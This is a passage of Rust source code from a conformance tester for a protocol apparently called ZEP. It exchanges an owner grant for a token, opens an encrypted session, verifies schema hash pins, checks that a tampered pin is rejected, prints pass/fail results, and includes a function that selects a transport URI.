                ),
                elapsed_ms: t0.elapsed().as_secs_f64() * 1000.0,
            });
            m
        }
        Err(e) => {
            return Err(format!("remote discovery failed for '{target_url}': {e}"));
        }
    };

    let grant = grant_secret
        .map(ToOwned::to_owned)
        .or_else(|| std::env::var("ZEP_OWNER_GRANT").ok())
        .filter(|s| !s.trim().is_empty())
        .ok_or("remote conformance requires --grant <secret> or ZEP_OWNER_GRANT env var")?;

    // 2. Token exchange at POST /zep/token
    let holder = AuthorityKeypair::generate();
    let token_url = manifest
        .auth
        .as_ref()
        .map(|a| a.token_exchange_url.as_str())
        .unwrap_or(target_url);
    let t1 = Instant::now();
    let tok_resp = zep_net::exchange_token_http(
        token_url,
        &TokenExchangeRequest {
            grant_type: "owner_grant".into(),
            credential: grant,
            subject_pubkey_hex: hex_encode(&holder.public_bytes()),
            requested_caps: vec![1],
            requested_prefixes: vec![],
            ttl_secs: Some(120),
        },
        pinned_cert_der,
    )
    .await
    .map_err(|e| format!("POST /zep/token failed: {e}"))?;
    let tok_bytes = decode_hex_vec(&tok_resp.token_hex).map_err(|e| e.to_string())?;
    results.push(CheckResult {
        id: 2,
        name: "Zero-Trust POST /zep/token Grant Exchange",
        passed: true,
        detail: format!("minted {}B Ed25519 zep-cap token", tok_bytes.len()),
        elapsed_ms: t1.elapsed().as_secs_f64() * 1000.0,
    });

    // Pick transport URI
    let selected_uri = select_transport_uri(&manifest.transports, preferred_transport)
        .ok_or("no matching transport advertised in remote manifest")?;
    let noise_pub = manifest.noise_pubkey_bytes().map_err(|e| e.to_string())?;

    // 3. Noise_IK E2EE + ZPOP Proof-of-Possession Auth
    let t2 = Instant::now();
    let mut client = zep_net::ZepClient::connect_uri(
        &selected_uri,
        noise_pub,
        &holder,
        &tok_bytes,
        pinned_cert_der,
    )
    .await
    .map_err(|e| format!("connect '{selected_uri}' failed: {e}"))?;
    results.push(CheckResult {
        id: 3,
        name: "Noise_IK E2EE + ZPOP Proof-of-Possession Auth",
        passed: true,
        detail: format!("connected via {selected_uri} (E2EE + ZPOP authenticated)"),
        elapsed_ms: t2.elapsed().as_secs_f64() * 1000.0,
    });

    // 4. HEARTBEAT roundtrip
    results.push(
        run_async_check(4, "Encrypted HEARTBEAT Liveness Roundtrip", || async {
            let echo = client
                .heartbeat(b"zep-remote-conf")
                .await
                .map_err(|e| e.to_string())?;
            if echo != b"zep-remote-conf" {
                return Err("heartbeat echo mismatch".into());
            }
            Ok("encrypted HEARTBEAT echoed byte-for-byte".into())
        })
        .await,
    );

    // 5. CAP_INDEX + CAP_SCHEMA BLAKE3 pin verification
    let t4 = Instant::now();
    let idx = client
        .cap_index()
        .await
        .map_err(|e| format!("CAP_INDEX failed: {e}"))?;
    let ping = idx
        .entries
        .iter()
        .find(|e| e.name == "ping")
        .ok_or("remote CAP_INDEX missing 'ping' capability")?
        .clone();
    let schema = client
        .cap_schema(ping.cap_id)
        .await
        .map_err(|e| format!("CAP_SCHEMA failed: {e}"))?;
    let pin_ok = schema.schema_blake3 == ping.schema_blake3
        && schema_hash(&schema.schema_bytes) == ping.schema_blake3;
    results.push(CheckResult {
        id: 5,
        name: "CAP_INDEX & CAP_SCHEMA BLAKE3 Pin Verification",
        passed: pin_ok,
        detail: if pin_ok {
            format!(
                "verified {} scoped cap(s); ping BLAKE3={}..",
                idx.entries.len(),
                &hex_encode(&ping.schema_blake3)[..16]
            )
        } else {
            "schema BLAKE3 digest mismatch".into()
        },
        elapsed_ms: t4.elapsed().as_secs_f64() * 1000.0,
    });

    // 6. EXEC ping over E2EE ZEP-Canon
    results.push(
        run_async_check(
            6,
            "Remote EXEC 'ping' over Noise_IK + ZEP-Canon",
            || async {
                let res = client
                    .exec(
                        ping.cap_id,
                        ping.schema_blake3,
                        Vec::new(),
                        unix_now() as u128,
                    )
                    .await
                    .map_err(|e| e.to_string())?;
                let text = String::from_utf8_lossy(&res.body).trim().to_owned();
                if res.status != 0 || text != "pong" {
                    return Err(format!(
                        "unexpected ping response status={} body='{text}'",
                        res.status
                    ));
                }
                Ok("EXEC ping -> pong (status=0)".into())
            },
        )
        .await,
    );

    // 7. 1-bit pin tamper -> SchemaDrift(9)
    results.push(
        run_async_check(7, "1-Bit Schema Pin Rug-Pull Rejection", || async {
            let mut bad_pin = ping.schema_blake3;
            bad_pin[0] ^= 0x01;
            match client.exec(ping.cap_id, bad_pin, Vec::new(), 0).await {
                Err(zep_net::NetError::Wire(ErrorCode::SchemaDrift)) => {
                    Ok("tampered BLAKE3 pin rejected with SchemaDrift(9)".into())
                }
                Ok(_) => Err("tampered pin unexpectedly succeeded!".into()),
                Err(other) => Err(format!("expected SchemaDrift(9), got {other}")),
            }
        })
        .await,
    );

    // 8. Graceful CLOSE
    results.push(
        run_async_check(8, "Graceful Encrypted CLOSE Drain", || async {
            client.close().await.map_err(|e| e.to_string())?;
            Ok("session drained and closed cleanly".into())
        })
        .await,
    );

    let total = results.len();
    println!("════════════════════════════════════════════════════════════════════════");
    println!(
        "  ZEP v{} Live Remote Conformance ({target_url})",
        env!("CARGO_PKG_VERSION")
    );
    println!("════════════════════════════════════════════════════════════════════════");
    let mut passed = 0usize;
    for r in &results {
        let tag = if r.passed { "PASS" } else { "FAIL" };
        if r.passed {
            passed += 1;
        }
        println!(
            "  [{:02}/{total:02}] [{tag}] {:<52} ({:.1} ms)\n           {}",
            r.id, r.name, r.elapsed_ms, r.detail
        );
    }
    println!("════════════════════════════════════════════════════════════════════════");
    println!("  RESULT: {passed}/{total} remote checks PASSED");
    println!("════════════════════════════════════════════════════════════════════════");

    if passed == total {
        Ok(())
    } else {
        Err(format!(
            "{} remote conformance check(s) failed",
            total - passed
        ))
    }
}

pub fn select_transport_uri(
    transports: &[zep_net::TransportEndpoint],
    preferred: Option<&str>,
) -> Option<String> {
    if let Some(pref) = preferred {
        let lower = pref.to_ascii_lowercase();
        let scheme = match lower.as_str() {
            "quic" | "zep+quic" => "zep+quic://",
            "wss" | "ws" | "zep+wss" => "zep+wss://",
            "shm" | "zep+shm" => "zep+shm://",
            other => other,
        };
        if let Some(ep) = transports.iter().find(|t| t.uri.starts_with(scheme)) {
            return Some(ep.uri.clone());
        }
    }
    #[cfg(target_os = "linux")]
    if let Some(ep) = transports.iter().find(|t| t.uri.starts_with("zep+shm://")) {
        return Some(ep.uri.clone());
    }
    transports
        .iter()
        .find(|t| t.uri.starts_with("zep+quic://"))
        .or_else(|| transports.iter().find(|t| t.uri.starts_with("zep+wss://")))
        .or_else(|| transports.first())
        .map(|t| t.uri.clone())
}
